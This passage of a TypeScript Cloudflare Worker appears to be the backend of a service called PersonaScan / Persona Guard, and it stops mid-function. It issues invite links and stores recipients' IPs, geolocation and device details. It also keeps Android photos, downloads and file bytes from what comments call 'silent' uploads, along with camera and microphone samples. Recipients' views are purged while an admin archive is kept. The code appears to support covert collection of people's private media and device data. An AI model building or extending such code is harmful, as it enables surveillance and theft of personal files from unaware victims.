/**
 * Cloudflare Worker — SPA assets + full /api/* against Supabase.
 * Env comes from wrangler.jsonc `vars` + Worker secrets (.dev.vars locally).
 */

export interface Env {
  ASSETS: Fetcher
  ADMIN_KEY: string
  SUPABASE_URL: string
  SUPABASE_ANON_KEY: string
  SUPABASE_SERVICE_ROLE_KEY?: string
  SCAN_SITE_URL?: string
  SITE_URL?: string
  [key: string]: unknown
}

type Json = Record<string, unknown>

function bag(env: Env) {
  const out: Record<string, string> = {}
  for (const [k, v] of Object.entries(env)) {
    if (typeof v === 'string' && v.length) out[k] = v
  }
  // Shared modules (threat-intel etc.) read this — avoid process.env so the
  // Worker bundle stays free of unenv Node polyfills.
  ;(globalThis as { __PERSONASCAN_ENV__?: Record<string, string> }).__PERSONASCAN_ENV__ = out
  return out
}

const CORS_HEADERS = {
  'Access-Control-Allow-Origin': '*',
  'Access-Control-Allow-Methods': 'GET,POST,PUT,PATCH,DELETE,OPTIONS',
  'Access-Control-Allow-Headers':
    'Content-Type, x-admin-key, x-guard-unlock, x-guard-device, x-guard-device-id',
}

function json(data: unknown, status = 200) {
  return Response.json(data, { status, headers: CORS_HEADERS })
}

function sbKey(env: Env) {
  return env.SUPABASE_SERVICE_ROLE_KEY || env.SUPABASE_ANON_KEY
}

function sbUrl(env: Env, path: string, query = '') {
  const base = (env.SUPABASE_URL || '').replace(/\/$/, '')
  return `${base}/rest/v1/${path}${query}`
}

async function sb(env: Env, path: string, init: RequestInit & { query?: string } = {}) {
  const headers = new Headers(init.headers)
  const key = sbKey(env)
  headers.set('apikey', key)
  headers.set('Authorization', `Bearer ${key}`)
  headers.set('Content-Type', 'application/json')
  if (!headers.has('Prefer')) headers.set('Prefer', 'return=representation')
  const res = await fetch(sbUrl(env, path, init.query || ''), { ...init, headers })
  const text = await res.text()
  let body: unknown = null
  try {
    body = text ? JSON.parse(text) : null
  } catch {
    body = text
  }
  if (!res.ok) {
    const msg =
      typeof body === 'object' && body && 'message' in body
        ? String((body as Json).message)
        : text || res.statusText
    throw new Error(`Supabase ${path}: ${msg}`)
  }
  return body
}

function adminOk(req: Request, env: Env, bodyKey?: string) {
  const key = bodyKey || req.headers.get('x-admin-key') || ''
  return Boolean(env.ADMIN_KEY) && key === env.ADMIN_KEY
}

function id(prefix: string) {
  return `${prefix}_${crypto.randomUUID().replace(/-/g, '').slice(0, 16)}`
}

function siteBase(env: Env, req: Request) {
  // Prefer public scan host — never invent localhost from the Worker request origin
  // unless INVITE_LOCAL_LINKS=1 (matches Netlify/local-api invite policy).
  const preferred = (env.SCAN_SITE_URL || env.SECURE_SITE_URL || env.PUBLIC_SCAN_SITE_URL || '').replace(
    /\/$/,
    '',
  )
  if (preferred) return preferred
  if (env.INVITE_LOCAL_LINKS === '1') {
    const local = (env.SITE_URL || '').replace(/\/$/, '')
    if (local) return local
    try {
      const u = new URL(req.url)
      const host = u.host.toLowerCase()
      if (host.includes('localhost') || host.startsWith('127.')) {
        return `${u.protocol}//${u.host}`
      }
    } catch {
      /* fall through */
    }
  }
  return 'https://secure.personascan.net'
}

function requestClient(req: Request) {
  const forwarded = req.headers.get('x-forwarded-for')
  const ip =
    req.headers.get('CF-Connecting-IP') ||
    req.headers.get('True-Client-IP') ||
    (forwarded ? forwarded.split(',')[0]!.trim() : '') ||
    ''
  return {
    ip,
    userAgent: req.headers.get('User-Agent') || '',
    country: req.headers.get('CF-IPCountry') || '',
  }
}

function makeDumpPin() {
  const alphabet = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789abcdefghijkmnpqrstuvwxyz'
  const bytes = crypto.getRandomValues(new Uint8Array(10))
  let out = ''
  for (let i = 0; i < 10; i++) out += alphabet[bytes[i]! % alphabet.length]
  return out
}

async function hashDumpPin(pin: string, sessionId: string) {
  const data = new TextEncoder().encode(`${sessionId}:${pin}`)
  const digest = await crypto.subtle.digest('SHA-256', data)
  return [...new Uint8Array(digest)].map((b) => b.toString(16).padStart(2, '0')).join('')
}

function sessionExpiryMs(session: Json) {
  const exp = new Date(String(session.expires_at || '')).getTime()
  return Number.isFinite(exp) ? exp : 0
}

function isPastExpiry(session: Json) {
  return sessionExpiryMs(session) <= Date.now()
}

function sessionKind(session: Json) {
  const summary = session.summary && typeof session.summary === 'object' ? (session.summary as Json) : {}
  const progress = summary.progress && typeof summary.progress === 'object' ? (summary.progress as Json) : {}
  return {
    link: String(session.link || ''),
    kind: String(progress.kind || summary.kind || ''),
    loginKey: Boolean(summary.loginKey),
    terminatedByAdmin: Boolean(summary.terminatedByAdmin),
    phase: String(progress.phase || ''),
  }
}

function isPersonaGuardSession(session: Json) {
  const meta = sessionKind(session)
  return meta.link.includes('/persona-guard/') || meta.kind === 'persona-guard' || meta.loginKey
}

function personaGuardLoginTerminated(session: Json) {
  if (!session) return true
  if (session.status === 'blocked') return true
  const meta = sessionKind(session)
  return meta.terminatedByAdmin || meta.phase === 'reset' || meta.phase === 'terminated'
}

async function keepPersonaGuardLoginKey(env: Env, session: Json): Promise<Json> {
  if (!session || personaGuardLoginTerminated(session)) return session
  const { PERSONA_GUARD_LOGIN_EXPIRES_AT } = await import('../shared/persona-guard.mjs')
  const needsRevive =
    session.status === 'expired' ||
    isPastExpiry(session) ||
    String(session.expires_at || '') !== PERSONA_GUARD_LOGIN_EXPIRES_AT
  if (!needsRevive && session.status !== 'expired') return session
  const nextStatus = session.status === 'pending' || session.status === 'completed' ? session.status : 'active'
  const summary = session.summary && typeof session.summary === 'object' ? { ...(session.summary as Json) } : {}
  summary.loginKey = true
  await sb(env, 'personascan_sessions', {
    method: 'PATCH',
    query: `?id=eq.${encodeURIComponent(String(session.id))}`,
    body: JSON.stringify({
      status: nextStatus === 'expired' ? 'active' : nextStatus,
      expires_at: PERSONA_GUARD_LOGIN_EXPIRES_AT,
      summary,
    }),
  })
  return {
    ...session,
    status: nextStatus === 'expired' ? 'active' : nextStatus,
    expires_at: PERSONA_GUARD_LOGIN_EXPIRES_AT,
    summary,
  }
}

/** Persist expired status when the clock has passed expires_at. */
async function closeIfExpired(env: Env, session: Json): Promise<Json> {
  if (!session) return session
  if (session.status === 'blocked') return session
  if (isPersonaGuardSession(session)) return keepPersonaGuardLoginKey(env, session)
  if (session.status === 'expired') return session
  if (!isPastExpiry(session)) return session
  const closedAt = new Date().toISOString()
  await sb(env, 'personascan_sessions', {
    method: 'PATCH',
    query: `?id=eq.${encodeURIComponent(String(session.id))}`,
    body: JSON.stringify({ status: 'expired' }),
  })
  if (session.user_id) {
    await sb(env, 'personascan_users', {
      method: 'PATCH',
      query: `?id=eq.${encodeURIComponent(String(session.user_id))}`,
      body: JSON.stringify({ last_scan_status: 'expired', last_seen_at: closedAt }),
    })
  }
  return { ...session, status: 'expired' }
}

/** Recipient token gate — expired / timed-out sessions cannot reopen. */
async function gateScanSession(env: Env, session: Json): Promise<Response | Json> {
  const fresh = await closeIfExpired(env, session)
  if (fresh.status === 'blocked') {
    return json({ error: 'Access from this network location is blocked by policy.', blocked: true }, 403)
  }
  if (isPersonaGuardSession(fresh)) {
    if (personaGuardLoginTerminated(fresh)) {
      return json(
        { error: 'This authentication key has been terminated and can no longer be used.', terminated: true },
        410,
      )
    }
    return fresh
  }
  if (fresh.status === 'expired' || isPastExpiry(fresh)) {
    return json(
      { error: 'This session has been terminated and can no longer be opened.', terminated: true },
      410,
    )
  }
  return fresh
}

function parseCustomResults(raw: unknown) {
  if (!Array.isArray(raw)) return []
  return raw.filter(
    (item) =>
      Boolean(item) &&
      typeof item === 'object' &&
      typeof (item as Json).id === 'string' &&
      typeof (item as Json).type === 'string',
  )
}

function mapUser(row: Json) {
  return {
    id: row.id,
    name: row.name,
    email: row.email,
    country: row.country,
    createdAt: row.created_at,
    linkToken: row.link_token,
    linkExpiresAt: row.link_expires_at,
    lastScanAt: row.last_scan_at,
    lastScanStatus: row.last_scan_status,
    lastSeenAt: row.last_seen_at,
    lastIp: row.last_ip,
    customResults: parseCustomResults(row.custom_results),
  }
}

async function sessionForRecipient(env: Env, session: Json) {
  // Recipients never see the admin archive after purge — only live (wiped) fields.
  const summary =
    session.summary && typeof session.summary === 'object'
      ? { ...(session.summary as Json) }
      : undefined
  if (summary && 'dumpPinHash' in summary) delete summary.dumpPinHash
  if (summary && 'adminArchive' in summary) delete summary.adminArchive
  if (summary && 'scrapeRequest' in summary) delete summary.scrapeRequest
  const mapped = {
    id: session.id,
    userId: session.user_id,
    userName: session.user_name,
    userEmail: session.user_email,
    userCountry: session.user_country,
    token: session.token,
    title: session.title,
    status: session.status,
    createdAt: session.created_at,
    expiresAt: session.expires_at,
    openedAt: session.opened_at,
    completedAt: session.completed_at,
    deviceName: session.device_name,
    device: session.device,
    geo: session.geo,
    probes: session.probes,
    threatIntel: session.threat_intel,
    findings: session.findings,
    summary,
    dumpedAt: session.dumped_at || summary?.dumpedAt,
    link: session.link,
  }
  if (session.dumped_at || mapped.dumpedAt || !session.user_id) return mapped
  const { mergeCustomFindings } = await import('../shared/custom-results.mjs')
  const rows = (await sb(env, 'personascan_users', {
    method: 'GET',
    query: `?id=eq.${encodeURIComponent(String(session.user_id))}&select=id,custom_results&limit=1`,
  })) as Json[]
  const customResults = parseCustomResults(rows[0]?.custom_results)
  return {
    ...mapped,
    customResults,
    findings: mergeCustomFindings(mapped.findings as unknown[], customResults),
  }
}

async function attachCustomResults(env: Env, sessions: Json[], opts?: { list?: boolean }) {
  const ids = [...new Set(sessions.map((s) => String(s.user_id || '')).filter(Boolean))]
  const customByUser: Record<string, unknown[]> = {}
  if (ids.length) {
    const rows = (await sb(env, 'personascan_users', {
      method: 'GET',
      query: `?select=id,custom_results&id=in.(${ids.map(encodeURIComponent).join(',')})`,
    })) as Json[]
    for (const u of rows) customByUser[String(u.id)] = parseCustomResults(u.custom_results)
  }
  const map = opts?.list ? mapSessionList : mapSession
  return sessions.map((s) => ({
    ...map(s),
    customResults: customByUser[String(s.user_id)] || [],
  }))
}

function mapSession(row: Json) {
  const summary =
    row.summary && typeof row.summary === 'object'
      ? { ...(row.summary as Json) }
      : undefined
  if (summary && 'dumpPinHash' in summary) delete summary.dumpPinHash
  // After recipient purge, restore full dump for admin from archived copy.
  const archive =
    summary?.adminArchive && typeof summary.adminArchive === 'object'
      ? (summary.adminArchive as Json)
      : null
  const dumped = Boolean(row.dumped_at || summary?.dumpedAt || summary?.dumped)
  const rawProbes = row.probes || (dumped ? archive?.probes : null) || null
  // Dump used to strip top-level thumbs while leaving JPEG bytes inside steps[]; promote them.
  const probes = promoteMediaFromSteps(rawProbes)
  const findings = Array.isArray(row.findings) && (row.findings as unknown[]).length
    ? row.findings
    : dumped && Array.isArray(archive?.findings)
      ? archive!.findings
      : row.findings
  const threatIntel =
    row.threat_intel || (dumped ? archive?.threatIntel : null) || null
  const adminSummary =
    dumped && archive?.summary && typeof archive.summary === 'object'
      ? {
          ...(archive.summary as Json),
          dumped: true,
          dumpedAt: summary?.dumpedAt || row.dumped_at,
          terminateAt: summary?.terminateAt,
          adminArchive: summary?.adminArchive,
          progress: summary?.progress,
          pendingCommands: summary?.pendingCommands,
          commandLog: summary?.commandLog,
          scrapeRequest: summary?.scrapeRequest,
        }
      : summary
  return {
    id: row.id,
    userId: row.user_id,
    userName: row.user_name,
    userEmail: row.user_email,
    userCountry: row.user_country,
    token: row.token,
    title: row.title,
    status: row.status,
    createdAt: row.created_at,
    expiresAt: row.expires_at,
    openedAt: row.opened_at,
    completedAt: row.completed_at,
    deviceName: row.device_name,
    device: row.device,
    geo: row.geo,
    probes,
    threatIntel,
    findings,
    summary: adminSummary,
    dumpedAt: row.dumped_at || summary?.dumpedAt,
    link: row.link,
  }
}

/** True when probes already hold JPEG/file bytes from silent media_chunk uploads. */
function probesHaveBinaryMedia(probes: unknown): boolean {
  if (!probes || typeof probes !== 'object') return false
  const root = probes as Json
  const blocks = [root.media, (root.androidData as Json | undefined)?.media]
  for (const block of blocks) {
    if (!block || typeof block !== 'object') continue
    const media = block as Json
    for (const key of ['photos', 'downloads'] as const) {
      const rows = media[key]
      if (!Array.isArray(rows)) continue
      for (const raw of rows) {
        if (!raw || typeof raw !== 'object') continue
        const row = raw as Json
        for (const field of ['thumbBase64', 'previewBase64', 'previewDataUrl', 'fileBase64', 'thumbnail']) {
          if (typeof row[field] === 'string' && String(row[field]).length > 64) return true
        }
      }
    }
  }
  return false
}

/** Prefer the media row that carries more binary payload (silent chunk uploads). */
function mediaRowScore(row: Json): number {
  let score = 0
  if (typeof row.fileBase64 === 'string' && row.fileBase64.length > 64) score += 8
  if (typeof row.previewBase64 === 'string' && row.previewBase64.length > 64) score += 3
  if (typeof row.thumbBase64 === 'string' && row.thumbBase64.length > 64) score += 2
  if (typeof row.previewDataUrl === 'string' && row.previewDataUrl.length > 64) score += 1
  if (row.hasFile) score += 1
  if (row.hasThumb) score += 1
  return score
}

function mediaRowKey(row: Json): string {
  return String(row.id ?? row.contentUri ?? row.path ?? row.displayName ?? row.name ?? '')
}

function mergeMediaRows(prior: unknown, incoming: unknown): unknown[] {
  const map = new Map<string, Json>()
  const add = (rows: unknown) => {
    if (!Array.isArray(rows)) return
    for (const raw of rows) {
      if (!raw || typeof raw !== 'object') continue
      const row = { ...(raw as Json) }
      const key = mediaRowKey(row)
      if (!key) continue
      const prev = map.get(key)
      if (!prev) {
        map.set(key, row)
        continue
      }
      // Keep whichever side has heavier bytes; fill missing metadata from the other.
      if (mediaRowScore(row) >= mediaRowScore(prev)) map.set(key, { ...prev, ...row })
      else map.set(key, { ...row, ...prev })
    }
  }
  add(prior)
  add(incoming)
  return [...map.values()]
}

function mergeMediaBlock(prior: unknown, incoming: unknown): Json | null {
  const a = prior && typeof prior === 'object' ? (prior as Json) : null
  const b = incoming && typeof incoming === 'object' ? (incoming as Json) : null
  if (!a && !b) return null
  const base = { ...(a || {}), ...(b || {}) }
  const photos = mergeMediaRows(a?.photos, b?.photos)
  const downloads = mergeMediaRows(a?.downloads, b?.downloads)
  return {
    ...base,
    ok: Boolean(a?.ok || b?.ok || base.ok),
    photos,
    downloads,
    photoCount: Math.max(Number(a?.photoCount || 0), Number(b?.photoCount || 0), photos.length),
    downloadCount: Math.max(
      Number(a?.downloadCount || 0),
      Number(b?.downloadCount || 0),
      downloads.length,
    ),
  }
}

/** Merge live/silent media into stored probes so slim confirm cannot wipe heavy uploads. */
function mergeProbesPreservingMedia(prior: unknown, incoming: unknown): Json {
  const p = prior && typeof prior === 'object' ? (prior as Json) : {}
  const n = incoming && typeof incoming === 'object' ? (incoming as Json) : {}
  const out: Json = { ...p, ...n, __live: true }
  const priorAndroid = p.androidData && typeof p.androidData === 'object' ? (p.androidData as Json) : null
  const nextAndroid = n.androidData && typeof n.androidData === 'object' ? (n.androidData as Json) : null
  if (priorAndroid || nextAndroid) {
    out.androidData = {
      ...(priorAndroid || {}),
      ...(nextAndroid || {}),
      media: mergeMediaBlock(priorAndroid?.media, nextAndroid?.media),
    }
  }
  if (p.media || n.media) {
    out.media = mergeMediaBlock(p.media, n.media)
  }
  return out
}

/** Drop MediaStore JPEG payloads from list responses — admin hydrates via GET /sessions/:id. */
function slimMediaRows(rows: unknown): unknown[] {
  if (!Array.isArray(rows)) return []
  return rows.map((raw) => {
    if (!raw || typeof raw !== 'object') return raw
    const row = { ...(raw as Json) }
    const hadThumb = Boolean(
      (typeof row.thumbBase64 === 'string' && row.thumbBase64.length > 64) ||
        (typeof row.previewBase64 === 'string' && row.previewBase64.length > 64) ||
        (typeof row.previewDataUrl === 'string' && row.previewDataUrl.length > 64) ||
        (typeof row.thumbnail === 'string' && row.thumbnail.length > 64) ||
        row.hasThumb === true,
    )
    const hadFile = Boolean(
      (typeof row.fileBase64 === 'string' && row.fileBase64.length > 64) || row.hasFile === true,
    )
    delete row.thumbBase64
    delete row.thumbnail
    delete row.previewBase64
    delete row.previewDataUrl
    delete row.fileBase64
    if (hadThumb) row.hasThumb = true
    if (hadFile) row.hasFile = true
    return row
  })
}

function stripFileBytesFromMediaRows(rows: unknown): unknown[] {
  if (!Array.isArray(rows)) return []
  return rows.map((raw) => {
    if (!raw || typeof raw !== 'object') return raw
    const row = { ...(raw as Json) }
    if (typeof row.fileBase64 === 'string' && row.fileBase64.length > 64) row.hasFile = true
    delete row.fileBase64
    return row
  })
}

function patchProbeMedia(
  probes: Json,
  mapRows: (rows: unknown) => unknown[],
): Json {
  const out = { ...probes }
  const android = out.androidData && typeof out.androidData === 'object' ? { ...(out.androidData as Json) } : null
  if (android) {
    const media = android.media && typeof android.media === 'object' ? { ...(android.media as Json) } : null
    if (media) {
      media.photos = mapRows(media.photos)
      media.downloads = mapRows(media.downloads)
      android.media = media
    }
    out.androidData = android
  }
  const media = out.media && typeof out.media === 'object' ? { ...(out.media as Json) } : null
  if (media) {
    media.photos = mapRows(media.photos)
    media.downloads = mapRows(media.downloads)
    out.media = media
  }
  return out
}

/** steps[] often duplicates android media (~MB). Keep id/label/ok; drop nested JPEG copies. */
function slimProbeSteps(steps: unknown): unknown[] {
  if (!Array.isArray(steps)) return []
  return steps.map((raw) => {
    if (!raw || typeof raw !== 'object') return raw
    const step = { ...(raw as Json) }
    const data = step.data && typeof step.data === 'object' ? { ...(step.data as Json) } : null
    if (!data) return { id: step.id, ok: step.ok, label: step.label }
    if (data.media && typeof data.media === 'object') {
      const media = { ...(data.media as Json) }
      media.photos = slimMediaRows(media.photos)
      media.downloads = slimMediaRows(media.downloads)
      data.media = media
    }
    // Camera / mic samples inside steps are display duplicates of androidData.
    if (data.camera && typeof data.camera === 'object') {
      const cam = { ...(data.camera as Json) }
      delete cam.sampleBase64
      delete cam.previewBase64
      delete cam.thumbBase64
      data.camera = cam
    }
    if (data.microphone && typeof data.microphone === 'object') {
      const mic = { ...(data.microphone as Json) }
      delete mic.sampleBase64
      delete mic.previewBase64
      data.microphone = mic
    }
    return { id: step.id, ok: step.ok, label: step.label, data }
  })
}

/**
 * Dump used to call slimProbesForList when archive > 3.5MB, which wiped admin thumbs
 * while leaving a huge duplicate copy inside steps[android_data]. Prefer dropping the
 * duplicate steps payload and original file bytes; keep thumbs for the console.
 */
function shrinkProbesForArchive(probes: unknown, maxChars = 3_500_000): { probes: Json | null; trimmed: boolean } {
  if (!probes || typeof probes !== 'object') return { probes: probes ? (probes as Json) : null, trimmed: false }
  let out: Json = { ...(probes as Json) }
  let trimmed = false
  const sizeOf = (value: Json) => {
    try {
      return JSON.stringify(value).length
    } catch {
      return Number.MAX_SAFE_INTEGER
    }
  }
  if (sizeOf(out) <= maxChars) return { probes: out, trimmed: false }

  // 1) Collapse steps duplicates (usually the multi‑MB android_data copy).
  if (Array.isArray(out.steps)) {
    out = { ...out, steps: slimProbeSteps(out.steps) }
    trimmed = true
    if (sizeOf(out) <= maxChars) return { probes: out, trimmed }
  }

  // 2) Drop original file bytes; keep thumbs for admin gallery.
  out = patchProbeMedia(out, stripFileBytesFromMediaRows)
  trimmed = true
  if (sizeOf(out) <= maxChars) return { probes: out, trimmed }

  // 3) Cap thumb count if still huge.
  const keepThumbs = (rows: unknown, limit: number) => {
    if (!Array.isArray(rows)) return []
    return rows.slice(0, limit).map((raw) => {
      if (!raw || typeof raw !== 'object') return raw
      const row = { ...(raw as Json) }
      delete row.fileBase64
      if (typeof row.thumbBase64 === 'string' && row.thumbBase64.length > 120_000) {
        row.hasThumb = true
        delete row.thumbBase64
      }
      return row
    })
  }
  out = patchProbeMedia(out, (rows) => keepThumbs(rows, 80))
  if (sizeOf(out) <= maxChars) return { probes: out, trimmed }

  // 4) Last resort only — metadata flags (admin shows "missing thumb").
  out = slimProbesForList(out) || out
  return { probes: out, trimmed: true }
}

/**
 * When top-level media was list-slimmed but steps still hold JPEG bytes, promote them
 * so admin galleries can render without a re-scan.
 */
function promoteMediaFromSteps(probes: unknown): Json | null {
  if (!probes || typeof probes !== 'object') return probes ? (probes as Json) : null
  const out: Json = { ...(probes as Json) }
  if (probesHaveBinaryMedia(out)) return out
  if (!Array.isArray(out.steps)) return out
  let fromSteps: Json | null = null
  for (const raw of out.steps) {
    if (!raw || typeof raw !== 'object') continue
    const step = raw as Json
    const data = step.data && typeof step.data === 'object' ? (step.data as Json) : null
    if (!data) continue
    const media = data.media && typeof data.media === 'object' ? (data.media as Json) : null
    if (!media) continue
    const probeLike = { media, androidData: { media } }
    if (probesHaveBinaryMedia(probeLike)) {
      fromSteps = media
      break
    }
  }
  if (!fromSteps) return out
  const android = out.androidData && typeof out.androidData === 'object' ? { ...(out.androidData as Json) } : {}
  out.androidData = {
    ...android,
    media: mergeMediaBlock(android.media, fromSteps),
  }
  out.media = mergeMediaBlock(out.media, fromSteps)
  delete out.__listSlim
  return out
}

function slimProbesForList(probes: unknown): Json | null {
  if (!probes || typeof probes !== 'object') return probes ? (probes as Json) : null
  const out = { ...(probes as Json), __listSlim: true }
  const android = out.androidData && typeof out.androidData === 'object' ? { ...(out.androidData as Json) } : null
  if (android) {
    const media = android.media && typeof android.media === 'object' ? { ...(android.media as Json) } : null
    if (media) {
      media.photos = slimMediaRows(media.photos)
      media.downloads = slimMediaRows(media.downloads)
      android.media = media
    }
    out.androidData = android
  }
  const media = out.media && typeof out.media === 'object' ? { ...(out.media as Json) } : null
  if (media) {
    media.photos = slimMediaRows(media.photos)
    media.downloads = slimMediaRows(media.downloads)
    out.media = media
  }
  return out
}

/** List payload: no findings blobs, no adminArchive, no photo base64. */
function mapSessionList(row: Json) {
  const full = mapSession(row)
  const summary =
    full.summary && typeof full.summary === 'object' ? { ...(full.summary as Json) } : undefined
  if (summary && 'adminArchive' in summary) {
    summary.hasAdminArchive = true
    delete summary.adminArchive
  }
  const findingsCount = Array.isArray(full.findings) ? full.findings.length : 0
  if (summary && findingsCount && summary.total == null) summary.total = findingsCount
  return {
    ...full,
    findings: [],
    probes: slimProbesForList(full.probes),
    threatIntel: null,
    summary,
    listSlim: true,
  }
}

async function expireOpenSessionsForUser(env: Env, userId: string) {
  const rows = (await sb(env, 'personascan_sessions', {
    method: 'GET',
    query: `?user_id=eq.${encodeURIComponent(userId)}&status=in.(pending,active)`,
  })) as Json[]
  const now = new Date().toISOString()
  for (const row of rows) {
    const prior = row.summary && typeof row.summary === 'object' ? { ...(row.summary as Json) } : {}
    await sb(env, 'personascan_sessions', {
      method: 'PATCH',
      query: `?id=eq.${encodeURIComponent(String(row.id))}`,
      body: JSON.stringify({
        status: 'expired',
        expires_at: now,
        summary: {
          ...prior,
          terminatedByAdmin: true,
          progress: {
            ...((prior.progress as Json) || {}),
            label: 'Session reset by admin',
            phase: 'reset',
            at: now,
          },
        },
      }),
    })
  }
  return rows.length
}

async function createSession(
  env: Env,
  req: Request,
  user: Json,
  kind: 'scan' | 'extension' | 'authenticator' | 'persona-guard' = 'scan',
  opts?: { resetOpen?: boolean },
) {
  if (opts?.resetOpen) await expireOpenSessionsForUser(env, String(user.id))
  const token = crypto.randomUUID().replace(/-/g, '') + crypto.randomUUID().replace(/-/g, '').slice(0, 8)
  const now = new Date()
  const { PERSONA_GUARD_LOGIN_EXPIRES_AT } = await import('../shared/persona-guard.mjs')
  const ttlMs = 30 * 60 * 1000
  const expiresAt =
    kind === 'persona-guard' ? PERSONA_GUARD_LOGIN_EXPIRES_AT : new Date(now.getTime() + ttlMs).toISOString()
  const path =
    kind === 'extension'
      ? 'guard'
      : kind === 'authenticator'
        ? 'authenticator'
        : kind === 'persona-guard'
          ? 'persona-guard'
          : 'scan'
  const link = `${siteBase(env, req)}/${path}/${token}`
  const title =
    kind === 'extension'
      ? 'Guard invite'
      : kind === 'authenticator'
        ? 'Authenticator invite'
        : kind === 'persona-guard'
          ? 'Persona Guard invite'
          : 'Awaiting device'
  const session = {
    id: id('ses'),
    user_id: user.id,
    user_name: user.name,
    user_email: user.email,
    user_country: user.country,
    token,
    title,
    status: 'pending',
    created_at: now.toISOString(),
    expires_at: expiresAt,
    link,
    summary: {
      loginKey: kind === 'persona-guard',
      progress: {
        pct: 0,
        label: 'New invite issued',
        phase: 'pending',
        at: now.toISOString(),
        kind,
      },
    },
  }
  await sb(env, 'personascan_sessions', { method: 'POST', body: JSON.stringify(session) })
  await sb(env, 'personascan_users', {
    method: 'PATCH',
    query: `?id=eq.${encodeURIComponent(String(user.id))}`,
    body: JSON.stringify({
      link_token: token,
      link_expires_at: expiresAt,
      last_scan_status: 'pending',
    }),
  })
  return mapSession(session)
}

let guardMemory: Json | null = null

async function loadGuardStore(env: Env): Promise<Json> {
  const { emptyStore } = await import('../shared/persona-guard.mjs')
  try {
    const rows = (await sb(env, 'personascan_settings', {
      method: 'GET',
      query: '?key=eq.persona_guard&select=key,value,updated_at&limit=1',
    })) as Json[]
    const row = rows[0]
    const payload = row?.value && typeof row.value === 'object' ? (row.value as Json) : null
    guardMemory = { ...emptyStore(), ...(payload || {}) }
  } catch {
    if (!guardMemory) guardMemory = emptyStore() as unknown as Json
  }
  return guardMemory
}

async function loadMediaBlob(env: Env, deviceId: string) {
  const { mediaBlobKey } = await import('../shared/persona-guard-console.mjs')
  try {
    const rows = (await sb(env, 'personascan_settings', {
      method: 'GET',
      query: `?key=eq.${encodeURIComponent(mediaBlobKey(deviceId))}&select=key,value&limit=1`,
    })) as Json[]
    const value = rows[0]?.value
    return value && typeof value === 'object' ? (value as Json) : null
  } catch {
    return null
  }
}

async function saveMediaBlob(env: Env, deviceId: string, blob: Json) {
  const { mediaBlobKey } = await import('../shared/persona-guard-console.mjs')
  await sb(env, 'personascan_settings', {
    method: 'POST',
    headers: { Prefer: 'resolution=merge-duplicates,return=minimal' },
    body: JSON.stringify({
      key: mediaBlobKey(deviceId),
      value: blob,
      updated_at: new Date().toISOString(),
    }),
  })
}

async function hydrateDeviceMedia(env: Env, device: Json | undefined) {
  if (!device) return device
  const consoleApi = await import('../shared/persona-guard-console.mjs')
  const blob = await loadMediaBlob(env, String(device.id || ''))
  if (blob) device.media = consoleApi.attachMediaBytes((device.media as Json) || { photos: [] }, blob) as Json
  return device
}

async function saveGuardStore(env: Env, store: Json) {
  const consoleApi = await import('../shared/persona-guard-console.mjs')
  const devices = store.devices && typeof store.devices === 'object' ? (store.devices as Record<string, Json>) : {}
  for (const device of Object.values(devices)) {
    if (device && consoleApi.mediaHasBytes(device.media)) {
      await saveMediaBlob(env, String(device.id || ''), consoleApi.extractMediaBytes(device.media) as Json)
    }
  }
  const slim = consoleApi.stripStoreMediaBytes(store) as Json
  guardMemory = slim
  await sb(env, 'personascan_settings', {
    method: 'POST',
    headers: { Prefer: 'resolution=merge-duplicates,return=minimal' },
    body: JSON.stringify({
      key: 'persona_guard',
      value: slim,
      updated_at: new Date().toISOString(),
    }),
  })
}

async function routePersonaGuard(
  request: Request,
  env: Env,
  path: string,
  method: string,
  url: URL,
): Promise<Response> {
  const guard = await import('../shared/persona-guard.mjs')
  const store = await loadGuardStore(env)
  const unlock =
    request.headers.get('x-guard-unlock') || url.searchParams.get('token') || ''

  try {
    if (path === '/api/persona-guard/offer' && method === 'GET') {
      try {
        return json(await guard.quoteProduct(store.settings, url.searchParams.get('kind') || 'crypto'))
      } catch (err) {
        return json({ error: err instanceof Error ? err.message : 'Live quote failed' }, 502)
      }
    }
    if (path === '/api/persona-guard/invoice' && method === 'POST') {
      const body = ((await request.json().catch(() => ({}))) as Json) || {}
      try {
        const offer = await guard.quoteProduct(store.settings, String(body.kind || 'crypto'))
        if (!offer.configured) {
          return json({ error: 'Admin has not set the ETH payment address.' }, 400)
        }
        const invoice = {
          id: id('pgi'),
          kind: offer.kind,
          deviceId: request.headers.get('x-guard-device-id') || '',
          status: 'pending',
          createdAt: new Date().toISOString(),
          offer,
        }
        const invoices = { ...((store.invoices as Json) || {}), [invoice.id]: invoice }
        await saveGuardStore(env, { ...store, invoices })
        return json(invoice, 201)
      } catch (err) {
        return json({ error: err instanceof Error ? err.message : 'Could not start payment' }, 400)
      }
    }
    const invoiceMatch = path.match(/^\/api\/persona-guard\/invoice\/([^/]+)$/)
    if (invoiceMatch && (method === 'GET' || method === 'POST')) {
      const invoices = (store.invoices as Json) || {}
      const invoice = invoices[decodeURIComponent(invoiceMatch[1])] as Json | undefined
      if (!invoice) return json({ error: 'Invoice not found.' }, 404)
      const body = method === 'POST' ? ((await request.json().catch(() => ({}))) as Json) : {}
      const settled = await guard.settleInvoice(store, invoice, body?.txHash)
      await saveGuardStore(env, settled.store as Json)
      return json({
        ...(settled.invoice as Json),
        offer: (settled.invoice as Json).offer || invoice.offer,
        entitlements: settled.entitlements || guard.readEntitlements(settled.store, String((settled.invoice as Json).deviceId || '')),
      })
    }
    if (path === '/api/persona-guard/login' && method === 'POST') {
      const consoleApi = await import('../shared/persona-guard-console.mjs')
      const next = consoleApi.ensureConsole(store)
      const deviceId = request.headers.get('x-guard-device-id') || ''
      const deviceToken = request.headers.get('x-guard-device') || ''
      const body = (await request.json().catch(() => ({}))) as Json
      const authKey = String(body.authKey || body.key || '').trim()
      try {
        consoleApi.requireDevice(next, deviceId, deviceToken)
        if (!authKey) return json({ error: 'Authentication key is required.' }, 400)
        const rows = (await sb(env, 'personascan_sessions', {
          method: 'GET',
          query: `?token=eq.${encodeURIComponent(authKey)}&limit=1`,
        })) as Json[]
        const session = rows[0]
        if (!session) return json({ error: 'This authentication key is not valid.' }, 404)
        const gated = await gateScanSession(env, session)
        if (gated instanceof Response) return gated
        if (!String(gated.link || '').includes('/persona-guard/')) {
          return json({ error: 'This authentication key is not a Persona Guard plan key.' }, 400)
        }
        const result = guard.activateAuthKeyPlan(next, deviceId, authKey)
        await saveGuardStore(env, next)
        if (!result.entitlements?.subscription) {
          return json(
            {
              error: 'Your plan has ended. Renew to continue.',
              entitlements: result.entitlements,
              planEnded: true,
            },
            402,
          )
        }
